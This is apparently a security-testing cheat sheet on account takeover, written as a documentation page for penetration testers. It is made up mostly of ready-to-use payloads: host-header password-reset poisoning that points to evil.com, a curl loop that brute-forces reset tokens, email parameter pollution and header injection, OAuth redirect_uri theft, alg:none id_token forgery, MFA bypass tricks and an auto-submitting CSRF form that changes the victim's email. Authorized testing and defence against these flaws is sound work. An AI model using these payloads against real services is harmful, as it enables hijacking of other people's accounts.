---
title: "Account Takeover Cheat Sheet: Password Reset and Token Flaws"
description: >-
  Account takeover tests for password reset poisoning, leaked tokens, email confusion, OAuth linking, MFA changes and chained workflow flaws.
icon: user-shield
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Account Takeover

## Account Takeover — Cheat Sheet

{% hint style="info" %}
**What is Account Takeover?**

Account takeover occurs when a user can gain control of another account through authentication, recovery, or identity-binding flaws. Tests need two isolated accounts and a verified change in account access, rather than user enumeration or a suspicious response alone.
{% endhint %}

<details open>

<summary>Password Reset Poisoning (Host Header)</summary>

{% code title="classic reset poisoning" overflow="wrap" %}
```http
POST /reset HTTP/1.1
Host: evil.com

email=victim@target.com
```
{% endcode %}

{% code title="header-spoofing variant" overflow="wrap" %}
```http
Host: target.com
X-Forwarded-Host: evil.com
```
{% endcode %}

{% code title="Host parser confusion" overflow="wrap" %}
```http
Host: target.com:@evil.com
Host: target.com\nHost: evil.com
```
{% endcode %}

{% code title="secondary injection points" overflow="wrap" %}
```text
POST /reset
Host: target.com

email=victim@target.com&X-Forwarded-Host=evil.com
```
{% endcode %}

{% code title="token leak post-click" overflow="wrap" %}
```text
GET /reset?token=...  (Referer: https://evil.com)
```
{% endcode %}

</details>

<details open>

<summary>Reset Token Leakage &amp; Prediction</summary>

{% code title="token in response" overflow="wrap" %}
```text
Reset password, then inspect the JSON/HTML response and Set-Cookie for the token
```
{% endcode %}

{% code title="IDOR-style leak" overflow="wrap" %}
```text
GET /api/user?email=victim@target.com  →  look for resetToken / passwordResetToken field
```
{% endcode %}

{% code title="weak token generation" overflow="wrap" %}
```text
Request 3+ tokens and diff them (sequential, timestamp, or short numeric)
```
{% endcode %}

{% code title="OTP brute force" overflow="wrap" %}
```bash
for i in $(seq 0 9999); do curl -s "$URL/reset?token=$(printf '%04d' $i)" ...; done
```
{% endcode %}

{% code title="token lifecycle flaws" overflow="wrap" %}
```text
Reuse a token after it 'expired' or after a successful reset
```
{% endcode %}

{% code title="token/account decoupling" overflow="wrap" %}
```text
Submit token belonging to victim while logged in as attacker (no email binding)
```
{% endcode %}

</details>

<details open>

<summary>Email &amp; Identifier Confusion</summary>

{% code title="HPP on reset" overflow="wrap" %}
```text
email=victim@target.com&email=attacker@evil.com
```
{% endcode %}

{% code title="JSON type confusion" overflow="wrap" %}
```json
{"email":["victim@target.com","attacker@evil.com"]}
```
{% endcode %}

{% code title="email header injection" overflow="wrap" %}
```text
victim@target.com%0a%0dcc:attacker@evil.com  /  "victim@target.com"@evil.com
```
{% endcode %}

{% code title="identifier normalization" overflow="wrap" %}
```text
Register victim+x@gmail.com or VICTIM@target.com (Unicode/case normalization)
```
{% endcode %}

{% code title="pre-account / merge takeover" overflow="wrap" %}
```text
Register account with unverified email = victim@target.com, then trigger SSO merge
```
{% endcode %}

</details>

<details open>

<summary>OAuth / SSO Login Takeover</summary>

{% code title="code interception" overflow="wrap" %}
```text
GET /oauth/authorize?...&redirect_uri=https://evil.com&response_type=code
```
{% endcode %}

{% code title="state CSRF" overflow="wrap" %}
```text
Replace your code/token in the callback with the victim's (no state binding)
```
{% endcode %}

{% code title="client/aud confusion" overflow="wrap" %}
```text
Use a code/access_token issued for App-A on App-B's /oauth/callback
```
{% endcode %}

{% code title="broken account linking" overflow="wrap" %}
```text
Sign in with Google using email=victim@target.com on an app that links by email
```
{% endcode %}

{% code title="id_token forgery" overflow="wrap" %}
```text
Decode the id_token, swap the sub/email claim, drop the signature (alg:none)
```
{% endcode %}

{% code title="implicit token leak" overflow="wrap" %}
```text
Leak access_token from URL fragment via Referer / open redirect on the callback
```
{% endcode %}

</details>

<details open>

<summary>Email / 2FA Change &amp; MFA Bypass</summary>

{% code title="email change without re-auth" overflow="wrap" %}
```text
POST /account/email  {newEmail: attacker@evil.com}  — no current-password / re-auth
```
{% endcode %}

{% code title="MFA removal" overflow="wrap" %}
```text
Disable 2FA endpoint reachable without re-entering an OTP or password
```
{% endcode %}

{% code title="OTP brute force" overflow="wrap" %}
```text
Brute-force the 6-digit TOTP/SMS code — no rate limit / no attempt counter
```
{% endcode %}

{% code title="response/flow manipulation" overflow="wrap" %}
```text
Drop the 2FA step: go straight to the post-login endpoint after step-1 auth
```
{% endcode %}

{% code title="response tampering" overflow="wrap" %}
```text
Intercept the 2FA response and change {"verified":false} → true / 401 → 200
```
{% endcode %}

{% code title="MFA backdoor reuse" overflow="wrap" %}
```text
Use a leftover 'remember this device' token / backup code on the victim
```
{% endcode %}

</details>

<details open>

<summary>CSRF &amp; Response Manipulation Chains</summary>

{% code title="email-change CSRF" overflow="wrap" %}
```html
<form action=https://target.com/account/email method=POST><input name=email value=attacker@evil.com></form><script>document.forms[0].submit()</script>
```
{% endcode %}

{% code title="login CSRF" overflow="wrap" %}
```text
Login CSRF: auto-submit the attacker's credentials, then plant a stored payload
```
{% endcode %}

{% code title="OAuth link CSRF" overflow="wrap" %}
```text
GET /account/link-oauth?code=ATTACKER_CODE  (no state) via <img>
```
{% endcode %}

{% code title="client-side auth trust" overflow="wrap" %}
```text
Change HTTP/1.1 401/403 → 200, or {"success":false} → true in the login response
```
{% endcode %}

{% code title="reset → auto session" overflow="wrap" %}
```text
Submit reset-password POST without the old session, observe Set-Cookie auto-login
```
{% endcode %}

{% code title="verification step" overflow="wrap" %}
```text
Compare attacker vs victim sessions/JWTs side by side (session-compare)
```
{% endcode %}

</details>
